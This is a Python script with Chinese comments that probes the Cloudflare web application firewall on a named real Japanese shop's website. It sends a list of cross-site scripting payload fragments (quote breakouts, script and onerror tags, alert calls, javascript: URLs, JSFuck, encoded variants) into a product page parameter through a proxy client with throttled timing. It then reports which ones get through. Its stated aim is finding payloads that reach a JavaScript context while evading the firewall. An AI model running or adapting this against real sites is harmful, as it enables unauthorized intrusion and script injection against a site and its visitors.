"""测 Cloudflare WAF 的边界：哪些字符/组合被拦，哪些放行。

目的：找出"能进 JS 上下文但不过 WAF"的载荷形态。
"""
import sys
from urllib.parse import quote

sys.path.insert(0, "/mnt/c/Heisenberg")
sys.stdout.reconfigure(encoding="utf-8")
from shield.proxy import Client

B = "https://marutaka-iryo.co.jp"
BASE = "/Form/Product/ProductDetail.aspx?shop=0&pid=B53511&bid=main&cat="

CANDS = [
    # 单字符
    ("sq",        "'"),
    ("dq",        '"'),
    ("lt",        "<"),
    ("gt",        ">"),
    ("semi",      ";"),
    ("bslash",    "\\"),
    ("btick",     "`"),
    ("paren",     "()"),
    ("brace",     "{}"),
    ("slash",     "/"),
    ("eq",        "="),
    ("hash",      "#"),
    # 组合
    ("sq-semi",   "';"),
    ("sq-paren",  "')"),
    ("sq-brace",  "'}"),
    ("sq-slash",  "'/"),
    ("sq-comment","'//"),
    ("tag-open",  "<x"),
    ("tag-script","<script"),
    ("script-close", "script>"),
    ("img-onerr","<img onerror="),
    ("alert",     "alert(1)"),
    ("js-protocol","javascript:"),
    ("alert-noparen", "alert`1`"),
    ("constructor", "constructor"),
    ("proto",     "__proto__"),
    # 编码绕过候选
    ("sq-htmlent", "&#39;"),
    ("sq-hex",    "%27"),
    ("tag-hex",   "%3Cscript%3E"),
    ("unicode-sq","\\u0027"),
    ("unicode-lt","\\u003c"),
    ("jsfuck",    "[][(![]+[])[+[]]]"),
]

c = Client(rotate_every=0, min_gap=0.45, max_gap=0.9)
c.new_session()
c.get(B + "/", fetch_site="none")

rows = []
for name, p in CANDS:
    url = B + BASE + quote(p, safe="")
    try:
        r = c.get(url, fetch_site="same-origin", referer=B + "/")
    except Exception as e:
        print(f"  {name:14} EXC {e}")
        continue
    waf = "cf-wrapper" in r.text or "cf-alert" in r.text
    rows.append((name, p, r.status, waf))
    print(f"  {name:14} {p!r:22} status={r.status:3}  WAF={'BLOCK' if waf else 'pass'}")

print("\n== 放行的（可进 JS 上下文）")
for name, p, st, waf in rows:
    if not waf and st in (200, 404, 302):
        print(f"  {name:14} {p!r}")
